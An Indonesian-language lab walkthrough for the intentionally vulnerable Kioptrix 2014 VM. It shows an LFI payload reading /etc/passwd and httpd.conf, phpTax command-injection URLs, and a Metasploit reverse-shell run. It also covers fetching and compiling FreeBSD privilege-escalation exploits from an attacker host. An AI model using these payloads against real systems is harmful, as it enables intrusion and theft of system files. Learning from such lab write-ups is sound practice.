# Kioptrix 2014 (Level 5) — Walkthrough

Dokumentasi lengkap proses setup VM hingga mendapatkan akses sebagai user `www`, termasuk kendala-kendala yang terjadi selama proses setup VirtualBox.

## 1. Setup VM di VirtualBox

VM diunduh sebagai arsip `.tar.bz2` berisi satu file `.vmdk` (tanpa `.vmx`), sehingga VM dibuat manual di VirtualBox.

**Kendala #1 — CPU doesn’t support long mode** VM awalnya dibuat dengan `--ostype Linux26` (32-bit), sehingga VirtualBox tidak expose fitur 64-bit ke guest meski kernel-nya 64-bit. Diperbaiki dengan:

```bash
VBoxManage modifyvm "KioptrixVM5" --ostype "FreeBSD_64"
VBoxManage modifyvm "KioptrixVM5" --hwvirtex on
VBoxManage modifyvm "KioptrixVM5" --nestedpaging on
```

**Kendala #2 — Kernel panic / reboot loop** Setelah long mode aktif, FreeBSD mengalami `panic: page fault` dan auto-reboot berulang. Disebabkan oleh fitur *Unrestricted Guest Execution* VirtualBox modern yang tidak kompatibel dengan kernel FreeBSD 9 (2012). Diperbaiki dengan:

```bash
VBoxManage modifyvm "KioptrixVM5" --vtxux off
VBoxManage modifyvm "KioptrixVM5" --chipset ich9
VBoxManage modifyvm "KioptrixVM5" --ioapic on
VBoxManage modifyvm "KioptrixVM5" --paravirtprovider none
```

**Kendala #3 — mountroot gagal (`/dev/da0p2` not found)** Disk ter-attach ke IDE controller, sehingga device muncul sebagai `ad0`, bukan nama yang diharapkan kernel. Dipindah ke SATA controller:

```bash
VBoxManage storageattach "KioptrixVM5" --storagectl "IDE Controller" --port 0 --device 0 --type hdd --medium none
VBoxManage storagectl "KioptrixVM5" --name "SATA Controller" --add sata --controller IntelAhci
VBoxManage storageattach "KioptrixVM5" --storagectl "SATA Controller" --port 0 --device 0 --type hdd --medium "Kioptrix2014.vmdk"
```

Setelah pindah ke SATA, disk terbaca sebagai `ada0`. Root filesystem di-mount manual sekali di prompt `mountroot>` dengan:

```
ufs:/dev/ada0p2
```

Setelah itu VM boot normal hingga pesan “Welcome to Kioptrix VM 2014”.

**Kendala #4 — NIC tidak dapat IP / tidak terdeteksi nmap** NIC default (PCnet/Am79C973) tidak cocok dengan driver yang dimuat kernel (`vmxnet.ko`). Diganti ke Intel PRO/1000:

```bash
VBoxManage modifyvm "KioptrixVM5" --nictype1 82540EM
```

Setelah itu VM terdeteksi di jaringan host-only pada `192.168.56.108`.

## 2. Enumerasi Jaringan

```bash
nmap -sn 192.168.56.0/24
nmap -sV -p- 192.168.56.108
```

Hasil:

- Port 80/tcp — Apache 2.2.21 (FreeBSD), mod\_ssl, DAV/2, PHP 5.3.8
- Port 8080/tcp — Apache yang sama, response 403 Forbidden di root

## 3. Enumerasi Web (Port 80)

**Gagal — gobuster dengan wordlist umum** `gobuster dir` dengan `common.txt` hanya menemukan file default Apache (`.htaccess`, `index.html`, dll), tidak menemukan apa pun yang berguna.

**Berhasil — membaca source HTML mentah**

```bash
curl http://192.168.56.108/
```

Ditemukan comment HTML yang dimatikan:

```html
<!-- <META HTTP-EQUIV="refresh" CONTENT="5;URL=pChart2.1.3/index.php"> -->
```

Ini mengarahkan ke folder tersembunyi `pChart2.1.3/examples/`.

## 4. LFI di pChart 2.1.3

Source `index.php` pada folder examples pChart menunjukkan:

```php
if (isset($_GET["Action"])) { 
    $Script = $_GET["Script"]; 
    highlight_file($Script); 
}
```

Parameter `Script` tidak disanitasi, sehingga bisa dipakai untuk membaca file arbitrary di sistem (Local File Inclusion / arbitrary file read).

**Catatan penting:** fungsi yang dipakai adalah `highlight_file()`, bukan `include()`. Artinya hanya bisa **membaca** source code file, tidak bisa **mengeksekusi** isinya — sehingga teknik log poisoning untuk RCE lewat vektor ini tidak berlaku.

Contoh penggunaan:

```bash
curl "http://192.168.56.108/pChart2.1.3/examples/index.php?Action=View&Script=/etc/passwd"
curl "http://192.168.56.108/pChart2.1.3/examples/index.php?Action=View&Script=/usr/local/etc/apache22/httpd.conf"
```

Dari `httpd.conf` ditemukan informasi krusial:

```apache
Listen 80
Listen 8080
...
SetEnvIf User-Agent ^Mozilla/4.0 Mozilla4_browser

<VirtualHost *:8080>
    DocumentRoot /usr/local/www/apache22/data2
    <Directory "/usr/local/www/apache22/data2">
        Allow from env=Mozilla4_browser
    </Directory>
</VirtualHost>
```

Akses ke port 8080 hanya diizinkan jika header `User-Agent` diawali `Mozilla/4.0` — inilah sebab port 8080 selalu menampilkan 403 Forbidden saat diakses dengan curl/nmap default.

## 5. Bypass User-Agent dan Penemuan phpTax

```bash
curl -A "Mozilla/4.0" http://192.168.56.108:8080/
```

Hasil: directory listing menampilkan folder `phptax/` — sebuah aplikasi lama (phpTax by William L. Berggren, 2003) yang rentan terhadap **CVE-2020-35774**, command injection lewat parameter `pfilez` pada `drawimage.php`.

## 6. Percobaan Command Injection Manual

**Gagal — injeksi manual via curl**

```bash
curl -A "Mozilla/4.0" "http://192.168.56.108:8080/phptax/drawimage.php?pfilez=a;id;"
curl -A "Mozilla/4.0" "http://192.168.56.108:8080/phptax/drawimage.php?pfilez=a;touch%20/tmp/pwned;"
```

Response berupa binary PNG valid di kedua kasus, dan verifikasi lewat LFI pChart terhadap `/tmp/pwned` / `/tmp/out.txt` selalu mengembalikan `Content-Length: 0` — ambigu, tidak bisa dipastikan apakah command benar-benar tereksekusi atau tidak (ternyata `highlight_file()` juga mengembalikan response kosong untuk file yang tidak ada, sehingga tidak bisa dipakai sebagai alat verifikasi yang andal).

## 7. Eksploitasi dengan Metasploit (Berhasil)

Karena verifikasi manual tidak meyakinkan, dialihkan ke modul Metasploit yang sudah teruji:

```
msfconsole
search phptax
use exploit/multi/http/phptax_exec
set payload cmd/unix/reverse
set rhost 192.168.56.108
set rport 8080
set lhost 192.168.56.1
set UserAgent Mozilla/4.0
run
```

Hasil: dua command shell session berhasil dibuka.

```
sessions -i 1
id
# uid=80(www) gid=80(www) groups=80(www)
```

**Akses awal sebagai user `www` berhasil didapat.**

Versi kernel target dikonfirmasi dengan:

```
uname -a
# FreeBSD kioptrix2014 9.0-RELEASE FreeBSD 9.0-RELEASE #0: Tue Jan 3 07:46:30 UTC 2012 amd64
```

## 8. Percobaan Privilege Escalation

**Gagal — exploit 28718.c (Intel SYSRET Kernel Privilege Escalation / CVE-2014-9661)**

File exploit diambil dari exploit-db:

```bash
searchsploit -m freebsd/local/28718
```

Ditransfer ke target (awalnya dicoba lewat `nc`, lalu beralih ke HTTP server Python + `fetch` bawaan FreeBSD karena status transfer `nc` sulit dipastikan selesai atau tidak):

```bash
# Attacker
python3 -m http.server 8000
# Target
fetch http://192.168.56.1:8000/28718.c
```

Compile dan jalankan:

```bash
gcc 28718.c -o a
./a
# Bus error (core dumped)
```

Exploit gagal dengan *bus error*. Penyebab paling mungkin: exploit SYSRET ini bergantung pada perilaku CPU fisik tertentu (bug di instruksi `SYSRET` Intel), dan virtualisasi VirtualBox tidak mereplikasi kondisi CPU tersebut secara akurat, sehingga exploit ini memang dikenal tidak reliable dijalankan di dalam VM.

Percobaan compile dengan `-m32` juga gagal karena header sistem FreeBSD murni 64-bit:

```bash
gcc -m32 28718.c -o a32
# error: width of 'sd_hibase' exceeds its type
```

**Solusi — beralih ke exploit CVE-2013-2171 (mmap/ptrace)**

Dicari alternatif lewat:

```bash
searchsploit freebsd privilege
```

Ditemukan: `FreeBSD 9.0 < 9.1 - 'mmap/ptrace' Local Privilege Escalation` (`freebsd/local/26368.c`) — exploit ini dikenal sebagai vektor privilege escalation yang dimaksudkan (intended) untuk mesin Kioptrix 2014, dan tidak bergantung pada bug CPU fisik seperti SYSRET sehingga lebih reliable di lingkungan VM.

*(Proses transfer, compile, dan eksekusi exploit ini merupakan langkah lanjutan yang sedang dikerjakan setelah dokumentasi ini dibuat.)*

## 9. Ringkasan Pelajaran dari Kendala-Kendala

| Masalah | Penyebab | Solusi |
| --- | --- | --- |
| CPU doesn’t support long mode | OS type 32-bit di konfigurasi VM | Set ostype ke `FreeBSD_64`, aktifkan hwvirtex |
| Kernel panic reboot loop | Unrestricted guest execution tidak kompatibel kernel lama | Matikan `vtxux`, ganti chipset ke `ich9`, `paravirtprovider none` |
| mountroot gagal | Disk di IDE controller, device naming salah | Pindah ke SATA controller, mount manual `ufs:/dev/ada0p2` |
| VM tidak terdeteksi di jaringan | NIC type tidak cocok dengan driver kernel | Ganti NIC type ke `82540EM` (Intel PRO/1000) |
| gobuster tidak menemukan apa-apa | Wordlist umum tidak memuat nama software spesifik (pChart) | Baca source HTML mentah, temukan comment tersembunyi |
| Port 8080 selalu 403 | Proteksi berbasis header User-Agent di httpd.conf | Spoof User-Agent jadi `Mozilla/4.0` |
| Verifikasi command injection manual gagal/ambigu | `highlight_file()` LFI tidak bisa dipakai untuk konfirmasi RCE dengan andal | Gunakan modul Metasploit yang sudah teruji (`phptax_exec`) |
| Transfer file via `nc` membingungkan | `nc` tidak memberi sinyal jelas kapan transfer selesai | Gunakan HTTP server Python + `fetch` bawaan FreeBSD |
| Exploit SYSRET (28718.c) bus error | Exploit bergantung bug CPU fisik, tidak reliable di VM | Ganti ke exploit mmap/ptrace (26368.c) yang lebih cocok untuk environment virtual |
